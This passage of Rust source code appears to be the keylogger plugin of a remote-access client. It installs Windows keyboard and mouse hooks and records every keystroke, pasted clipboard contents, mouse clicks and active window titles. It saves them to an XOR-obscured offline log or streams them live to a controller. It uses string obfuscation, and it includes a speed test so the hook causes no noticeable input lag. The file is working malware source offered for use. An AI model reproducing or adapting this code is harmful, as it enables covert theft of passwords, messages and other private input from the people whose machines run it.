                            
                            if current_hash != old_hash && old_hash != 0 && !clip_text.trim().is_empty() {
                                use base64::{Engine as _, engine::general_purpose};
                                let b64 = general_purpose::STANDARD.encode(clip_text.as_bytes());
                                raw_events.push(format!("\n\n[Clipboard Base64: {}]\n", b64));
                            } else if old_hash == 0 {
                                // Just initialization, don't spam the first clipboard fetch
                                LAST_CLIPBOARD_HASH.store(current_hash, Ordering::Relaxed);
                            }
                        }
                    }
                    
                    if !raw_events.is_empty() {
                        let hwnd = GetForegroundWindow();
                            let hwnd_val = hwnd.0 as isize;
                            
                            let mut new_window_banner = None;
                            {
                                let mut cache = WINDOW_CACHE.lock().unwrap();
                                if cache.hwnd != hwnd_val || cache.title.is_empty() {
                                    if let Some(new_info) = get_active_window_info() {
                                        let is_unknown = new_info.starts_with("Unknown Window");
                                        let same_hwnd = cache.hwnd == hwnd_val;
                                        let mut ignore = false;
                                        
                                        if same_hwnd {
                                            if is_unknown && !cache.title.starts_with("Unknown Window") {
                                                ignore = true;
                                            } else if new_info.contains("(Notepad.exe)") && cache.title.contains("(Notepad.exe)") {
                                                ignore = true;
                                            }
                                        }
                                        
                                        if !ignore {
                                            cache.title = new_info.clone();
                                            new_window_banner = Some(format!("\n\n[Active Window: {}]\n", new_info));
                                        }
                                        cache.hwnd = hwnd_val;
                                    }
                                }
                            }
                            
                            let mut buffer_to_send = String::new();
                            if let Some(banner) = new_window_banner {
                                buffer_to_send.push_str(&banner);
                            }
                            
                            for event in raw_events {
                                buffer_to_send.push_str(&event);
                            }
                            
                            let state = LOGGING_STATE.load(Ordering::SeqCst);
                            if (state & 2) != 0 {
                                use std::io::Write;
                                let path = get_offline_log_path();
                                let offset = std::fs::metadata(&path).map(|m| m.len() as usize).unwrap_or(0);
                                let encrypted = xor_encrypt_decrypt(buffer_to_send.as_bytes(), offset);
                                
                                // Append encrypted chunks to file
                                if let Ok(mut file) = std::fs::OpenOptions::new()
                                    .create(true)
                                    .append(true)
                                    .open(&path)
                                {
                                    let _ = file.write_all(&encrypted);
                                }
                            }
                            
                            if (state & 1) != 0 {
                                // Live streaming mode
                                let resp = ClientResponse {
                                    origin_plugin_id: PLUGIN_KEYLOGGER,
                                    status: shared::protocol::response::ResponseStatus::Success,
                                    message: None,
                                    data: Some(bincode::serialize(&KeyloggerResponse::Keystrokes { buffer: buffer_to_send }).unwrap_or_default()),
                                };
                                let _ = sender_clone.blocking_send(resp);
                            }
                    }
                }
            });

            // Run message loop to keep hook active - must not block on heavy IO!
            let mut msg = MSG::default();
            while GetMessageW(&mut msg, HWND(0), 0, 0).into() {
                if !is_any_logging_active() {
                    break;
                }
                
                let _ = windows::Win32::UI::WindowsAndMessaging::TranslateMessage(&msg);
                DispatchMessageW(&msg);
            }

            let _ = UnhookWindowsHookEx(hhook);
            let mouse_hook_id = HOOK_MOUSE_ID.swap(0, Ordering::SeqCst);
            if mouse_hook_id != 0 {
                let _ = UnhookWindowsHookEx(HHOOK(mouse_hook_id as isize));
            }
            HOOK_THREAD_ID.store(0, Ordering::SeqCst);
        }
    }

    #[cfg(windows)]
    unsafe extern "system" fn mouse_hook_callback(code: i32, wparam: WPARAM, lparam: LPARAM) -> LRESULT { unsafe {
        if code >= 0 && wparam.0 as u32 == windows::Win32::UI::WindowsAndMessaging::WM_LBUTTONDOWN {
            let ms_struct = &*(lparam.0 as *const windows::Win32::UI::WindowsAndMessaging::MSLLHOOKSTRUCT);
            let hwnd = GetForegroundWindow();
            let _ = MOUSE_CHANNEL.0.send((ms_struct.pt.x, ms_struct.pt.y, hwnd.0 as isize));
        }
        CallNextHookEx(HHOOK(0), code, wparam, lparam)
    }}

    #[cfg(windows)]
    unsafe extern "system" fn hook_callback(code: i32, wparam: WPARAM, lparam: LPARAM) -> LRESULT { unsafe {
        if code >= 0 && (wparam.0 as u32 == WM_KEYDOWN || wparam.0 as u32 == WM_SYSKEYDOWN) {
            let kbd_struct = &*(lparam.0 as *const KBDLLHOOKSTRUCT);
            let vk_code = kbd_struct.vkCode;
            
            // Sync Caps Lock state from the OS on every keystroke to prevent desync
            // (e.g. if Caps Lock was toggled while the hook wasn't installed)
            let real_caps = (GetKeyState(0x14) & 1) as u8;
            CAPS_LOCK_TOGGLED.store(real_caps, Ordering::Relaxed);
            
            let mut key_state = [0u8; 256];
            let _ = GetKeyboardState(&mut key_state);
            
            key_state[0x10] = (GetAsyncKeyState(0x10) >> 8) as u8; // VK_SHIFT
            key_state[0x11] = (GetAsyncKeyState(0x11) >> 8) as u8; // VK_CONTROL
            key_state[0x12] = (GetAsyncKeyState(0x12) >> 8) as u8; // VK_MENU (Alt)
            key_state[0x14] = real_caps; // VK_CAPITAL (Caps Lock) — from OS state
            
            let scan_code = MapVirtualKeyW(vk_code, MAPVK_VK_TO_VSC);
            let mut char_buffer = [0u16; 5];
            
            let hwnd = GetForegroundWindow();
            let thread_id = GetWindowThreadProcessId(hwnd, None);
            let hkl = GetKeyboardLayout(thread_id);
            
            let res = ToUnicodeEx(
                vk_code,
                scan_code,
                &key_state,
                &mut char_buffer,
                4, // 4 = Do not change keyboard state (avoids breaking dead keys)
                hkl,
            );

            let ctrl_pressed = key_state[0x11] != 0;
            let alt_pressed = key_state[0x12] != 0;
            
            let mut custom_action = String::new();
            if ctrl_pressed && !alt_pressed {
                if vk_code == 0x56 { // V
                    if let Some(clip) = get_clipboard_text_win32() {
                        if !clip.trim().is_empty() {
                            custom_action = format!("[PASTED: {}]", clip);
                        }
                    }
                } else if vk_code == 0x41 { // A (Select All)
                    custom_action = "[SELECT_ALL]".to_string();
                }
            }

            let out = if !custom_action.is_empty() {
                custom_action
            } else if res > 0 {
                let chars = std::slice::from_raw_parts(char_buffer.as_ptr(), res as usize);
                let mut s = String::new();
                for &c in chars {
                    if c >= 32 {
                        s.push(std::char::from_u32(c as u32).unwrap_or(std::char::REPLACEMENT_CHARACTER));
                    } else {
                        match c {
                            8 => s.push_str("[BACKSPACE]"),
                            9 => s.push_str("[TAB]"),
                            10 | 13 => s.push('\n'),
                            27 => s.push_str("[ESC]"),
                            _ => {} // Ignore other control chars like Ctrl+C (3), Ctrl+V (22)
                        }
                    }
                }
                s
            } else {
                // Handle special keys manually if ToUnicodeEx fails or for non-printable keys
                match vk_code {
                    0x08 => "[BACKSPACE]".to_string(),
                    0x09 => "[TAB]".to_string(),
                    0x0D => "\n".to_string(),
                    0x1B => "[ESC]".to_string(),
                    0x20 => " ".to_string(),
                    0x2E => "[DEL]".to_string(),
                    _ => "".to_string(),
                }
            };

            if !out.is_empty() {
                let _ = KEY_CHANNEL.0.send(out);
            }
        }
        CallNextHookEx(HHOOK(0), code, wparam, lparam)
    }}

    #[cfg(windows)]
    fn fetch_offline_logs(&self) -> Result<KeyloggerResponse> {
        use std::io::Read;
        let path = get_offline_log_path();
        if !path.exists() {
            return Ok(KeyloggerResponse::OfflineLogsFetched { data: Vec::new() });
        }
        
        if let Ok(mut file) = std::fs::File::open(&path) {
            let mut encrypted_data = Vec::new();
            if file.read_to_end(&mut encrypted_data).is_ok() {
                let decrypted_data = xor_encrypt_decrypt(&encrypted_data, 0);
                return Ok(KeyloggerResponse::OfflineLogsFetched { data: decrypted_data });
            }
        }
        
        Ok(KeyloggerResponse::Error(obf_macro::obf!("Failed to read offline log file").to_string()))
    }

    #[cfg(windows)]
    fn clear_offline_logs(&self) -> Result<KeyloggerResponse> {
        let path = get_offline_log_path();
        if path.exists()
            && let Err(e) = std::fs::remove_file(path) {
                return Ok(KeyloggerResponse::Error(format!("Failed to delete offline log file: {}", e)));
            }
        Ok(KeyloggerResponse::OfflineLogsCleared)
    }

    #[cfg(not(windows))]
    fn start(&self) -> Result<KeyloggerResponse> {
        Ok(KeyloggerResponse::Error(obf_macro::obf!("Keylogger is only supported on Windows").to_string()))
    }

    #[cfg(not(windows))]
    fn stop(&self) -> Result<KeyloggerResponse> {
        Ok(KeyloggerResponse::Error(obf_macro::obf!("Keylogger is only supported on Windows").to_string()))
    }
}

#[async_trait]
impl Plugin for KeyloggerPlugin {
    fn id(&self) -> u16 {
        PLUGIN_KEYLOGGER
    }

    fn name(&self) -> &'static str {
        "keylogger"
    }

    async fn handle_message(&self, action_id: u16, payload: &[u8]) -> Result<Option<Vec<u8>>> {
        if action_id == ACTION_KEYLOGGER {
            match bincode::deserialize::<KeyloggerAction>(payload) {
                Ok(req) => {
                    let response = match req {
                        #[cfg(windows)]
                        KeyloggerAction::Start => self.start()?,
                        #[cfg(windows)]
                        KeyloggerAction::Stop => self.stop()?,
                        #[cfg(windows)]
                        KeyloggerAction::StartOffline => self.start_offline()?,
                        #[cfg(windows)]
                        KeyloggerAction::StopOffline => self.stop_offline()?,
                        #[cfg(windows)]
                        KeyloggerAction::FetchOfflineLogs => self.fetch_offline_logs()?,
                        #[cfg(windows)]
                        KeyloggerAction::ClearOfflineLogs => self.clear_offline_logs()?,
                        #[cfg(not(windows))]
                        _ => KeyloggerResponse::Error("Keylogger is only supported on Windows".to_string()),
                    };
                    let encoded = bincode::serialize(&response)?;
                    Ok(Some(encoded))
                }
                Err(e) => {
                    tracing::error!("Failed to parse KeyloggerAction: {}", e);
                    let resp = KeyloggerResponse::Error(e.to_string());
                    Ok(Some(bincode::serialize(&resp)?))
                }
            }
        } else {
            Ok(None)
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::time::Instant;
    #[cfg(windows)]
    use windows::Win32::UI::WindowsAndMessaging::{WM_KEYDOWN, KBDLLHOOKSTRUCT};
    #[cfg(windows)]
    use windows::Win32::Foundation::{WPARAM, LPARAM};

    #[cfg(windows)]
    #[test]
    fn benchmark_hook_callback() {
        let iterations = 1000;
        
        let mut kbd_struct = KBDLLHOOKSTRUCT {
            vkCode: 0x41, // 'A' key
            scanCode: 0x1E,
            flags: windows::Win32::UI::WindowsAndMessaging::KBDLLHOOKSTRUCT_FLAGS(0),
            time: 0,
            dwExtraInfo: 0,
        };
        
        let wparam = WPARAM(WM_KEYDOWN as usize);
        let lparam = LPARAM(&mut kbd_struct as *mut _ as isize);
        
        // Spawn a thread to drain the channel so it doesn't block or OOM
        std::thread::spawn(|| {
            for _ in 0..100 {
                if let Ok(rx) = KEY_CHANNEL.1.try_lock() {
                    while rx.try_recv().is_ok() {}
                }
                std::thread::sleep(std::time::Duration::from_millis(10));
            }
        });

        let start = Instant::now();
        for _ in 0..iterations {
            unsafe {
                KeyloggerPlugin::hook_callback(0, wparam, lparam);
            }
        }
        let duration = start.elapsed();
        
        println!("Keylogger Hook Benchmark:");
        println!("Total time for {} iterations: {:?}", iterations, duration);
        println!("Average time per hook callback: {:?}", duration / iterations);
        
        // Fails the test if it takes more than 10ms per callback on average
        assert!(duration / iterations < std::time::Duration::from_millis(10), "Hook callback is too slow and will cause OS input lag!");
    }
}
